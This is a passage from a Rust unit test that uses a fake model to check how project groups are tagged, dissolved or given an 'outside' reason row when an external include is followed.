                super::super::fake::var(tag, vec![lit]),
            ];
            m.use_ok("image", at, "j", parts);
            let fake = FakeModel::new(vec![m.build()]);
            let (env, sel) = (
                crate::plugin::ProjectEnv::default(),
                super::super::fake::sel(),
            );
            let project = fake.project(&files, &env, &sel).expect("a model");
            let (states, parsed) =
                super::super::decide::uses(&fake, &ctx, &project, &env, &sel, &files).await;
            let groups = super::super::decide::check(&project, &states, &files);
            let gs = super::super::dissolve::step4a(
                &fake, &ctx, &project, &states, &parsed, groups, &files,
            )
            .await;
            let c = Some(AnywayCase::OutsideRun);
            let tagged = gs.iter().any(|g| g.cases.contains(&c));
            let skipped = gs.iter().all(|g| g.dissolved || g.rep.is_none());
            let looked_up = gs.iter().any(|g| g.rep.is_some());
            if followed {
                assert!(!tagged && skipped && !looked_up, "{gs:?}");
                let row = gs[0].row.as_ref().expect("a row");
                assert_eq!(row.class, ReasonClass::Outside);
                assert!(row.text.ends_with("an external include (read only)"));
            } else {
                assert!(tagged && looked_up, "the control is case C's: {gs:?}");
            }
        }
    }
}
